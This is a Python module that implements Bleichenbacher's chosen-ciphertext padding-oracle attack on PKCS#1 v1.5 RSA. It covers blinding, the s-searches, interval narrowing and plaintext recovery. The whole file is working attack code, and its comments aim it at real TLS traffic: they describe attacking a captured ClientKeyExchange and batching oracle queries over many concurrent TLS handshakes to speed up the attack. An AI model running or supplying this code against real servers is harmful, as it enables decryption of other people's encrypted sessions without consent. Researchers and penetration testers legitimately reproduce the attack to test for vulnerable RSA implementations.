"""Bleichenbacher's chosen-ciphertext attack against PKCS#1 v1.5 RSA.

Reference:
    Daniel Bleichenbacher, "Chosen Ciphertext Attacks Against Protocols
    Based on the RSA Encryption Standard PKCS #1", CRYPTO '98.

The implementation follows the paper's notation exactly:

    B   = 2^(8(k-2))                — the value where 0x00 0x02 begins
    [2B, 3B - 1]                    — the conforming-plaintext interval
    M   = list of [a, b] sub-ranges still possible for m
    s   = current multiplier such that O(c·s^e mod N) is true
    M'  = M narrowed using s

The four steps below correspond to §3 of the paper:

    Step 1 (blinding) — only run when c is not itself conforming.
    Step 2a (first search) — find the smallest s ≥ ceil(N / 3B) for which
                              c·s^e mod N is conforming.
    Step 2b (multiple-interval search) — increment s until conforming.
    Step 2c (single-interval narrow search) — bracket s using the current
                              [a, b] and an `r` value derived from it.
    Step 3 (narrow M) — replace each old interval with the conforming
                              sub-intervals reachable through s.
    Step 4 (terminate) — when M = {[a, a]}, return a.

The linear-search inner loops in step 1, 2a, 2b, and 2c each call the
oracle in a tight serial loop. When the oracle exposes a `batch`
method, those loops batch through it instead so the network
round-trips parallelise across many concurrent TLS handshakes; this
typically cuts wall-clock time by an order of magnitude. A purely
synthetic oracle without a `batch` method falls through to the
serial path automatically.
"""

from __future__ import annotations

from typing import Callable, List, Optional, Tuple

Interval = Tuple[int, int]
Oracle = Callable[[int], bool]


def attack(
    c: int,
    n: int,
    e: int,
    oracle: Oracle,
    progress: Callable[[int, int, int], None] | None = None,
    forward_batch: int = 64,
    range_batch: int = 256,
) -> int:
    """Recover plaintext m from ciphertext c using a PKCS#1 v1.5 padding oracle.

    Args:
        c:       target ciphertext as an integer (0 <= c < n).
        n:       RSA modulus.
        e:       RSA public exponent.
        oracle:  callable c' -> True iff (c'^d mod n) starts with 0x00 0x02.
                 If the oracle exposes `batch(list_of_c) -> list_of_bool`,
                 the algorithm uses it for parallel linear scans.
        progress: optional callback(iteration, num_intervals, log2_remaining).
        forward_batch: batch size for unbounded forward scans (steps 1, 2a, 2b).
        range_batch:   batch size for the bounded scan in step 2c.

    Returns:
        The recovered plaintext m as an integer (0 <= m < n).
    """
    k = (n.bit_length() + 7) // 8
    big_b = 1 << (8 * (k - 2))
    big_b2 = 2 * big_b
    big_b3 = 3 * big_b

    # Step 1: blinding. Skipped when c is already conforming, which is the
    # usual TLS case (we're attacking a real ClientKeyExchange that the
    # client built correctly).
    if oracle(c):
        s0 = 1
        c0 = c
    else:
        s0 = _scan_forward(oracle, c, e, n, s_start=2, batch_size=forward_batch)
        c0 = (c * pow(s0, e, n)) % n

    intervals: List[Interval] = [(big_b2, big_b3 - 1)]
    s = (n + big_b3 - 1) // big_b3  # Step 2a starting point: ceil(n / 3B).
    iteration = 0

    while True:
        iteration += 1

        if iteration == 1 or len(intervals) > 1:
            # Step 2a (first iteration) or Step 2b: linear search from s upward.
            s_start = s if iteration == 1 else s + 1
            s = _scan_forward(oracle, c0, e, n, s_start, batch_size=forward_batch)
        else:
            # Step 2c: single-interval search using r and the bound on s.
            a, b = intervals[0]
            r = (2 * (b * s - big_b2) + n - 1) // n  # ceil(2(bs - 2B) / n)
            found = None
            while found is None:
                s_lo = (big_b2 + r * n + b - 1) // b  # ceil((2B + rn) / b)
                s_hi = (big_b3 + r * n) // a          # floor((3B + rn) / a)
                found = _scan_range(oracle, c0, e, n, s_lo, s_hi, batch_size=range_batch)
                if found is None:
                    r += 1
            s = found

        # Step 3: narrow each interval using s.
        new_intervals: List[Interval] = []
        for a, b in intervals:
            r_lo = (a * s - big_b3 + 1 + n - 1) // n  # ceil((as - 3B + 1) / n)
            r_hi = (b * s - big_b2) // n              # floor((bs - 2B) / n)
            for r in range(r_lo, r_hi + 1):
                a_new = max(a, (big_b2 + r * n + s - 1) // s)
                b_new = min(b, (big_b3 - 1 + r * n) // s)
                if a_new <= b_new:
                    _merge_interval(new_intervals, (a_new, b_new))
        if not new_intervals:
            raise RuntimeError(
                "interval set went empty — oracle is inconsistent or arithmetic is off"
            )
        intervals = new_intervals

        if progress is not None:
            remaining = sum(b - a + 1 for a, b in intervals)
            progress(iteration, len(intervals), remaining.bit_length())

        # Step 4: termination.
        if len(intervals) == 1 and intervals[0][0] == intervals[0][1]:
            m_blinded = intervals[0][0]
            return (m_blinded * pow(s0, -1, n)) % n


def _scan_forward(
    oracle: Oracle,
    c0: int,
    e: int,
    n: int,
    s_start: int,
    batch_size: int = 64,
) -> int:
    """Smallest s >= s_start such that oracle((c0 * s^e) mod n) is True.

    Falls back to a serial loop when the oracle has no `batch` method,
    so synthetic in-process oracles still work without modification.
    """
    batch_fn = getattr(oracle, "batch", None)
    if not callable(batch_fn) or batch_size <= 1:
        s = s_start
        while not oracle((c0 * pow(s, e, n)) % n):
            s += 1
        return s

    s = s_start
    while True:
        cs = [(c0 * pow(s + i, e, n)) % n for i in range(batch_size)]
        results = batch_fn(cs)
        for i, r in enumerate(results):
            if r:
                return s + i
        s += batch_size


def _scan_range(
    oracle: Oracle,
    c0: int,
    e: int,
    n: int,
    s_lo: int,
    s_hi: int,
    batch_size: int = 256,
) -> Optional[int]:
    """Smallest s in [s_lo, s_hi] with oracle conforming, or None if no s qualifies."""
    if s_lo > s_hi:
        return None

    batch_fn = getattr(oracle, "batch", None)
    if not callable(batch_fn) or batch_size <= 1:
        for s in range(s_lo, s_hi + 1):
            if oracle((c0 * pow(s, e, n)) % n):
                return s
        return None

    s = s_lo
    while s <= s_hi:
        upper = min(s + batch_size, s_hi + 1)
        cs = [(c0 * pow(sx, e, n)) % n for sx in range(s, upper)]
        results = batch_fn(cs)
        for i, r in enumerate(results):
            if r:
                return s + i
        s = upper
    return None


def _merge_interval(intervals: List[Interval], new: Interval) -> None:
    """Insert `new` into `intervals`, merging any overlap with existing entries.

    The interval set in M can stay small in practice (often 1–3 entries)
    because successive narrowings usually collapse overlaps. This helper
    keeps the list canonical so Step 4's termination check is meaningful.
    """
    a, b = new
    merged: List[Interval] = []
    for x, y in intervals:
        if y < a - 1 or x > b + 1:
            merged.append((x, y))
        else:
            a = min(a, x)
            b = max(b, y)
    merged.append((a, b))
    intervals.clear()
    intervals.extend(merged)
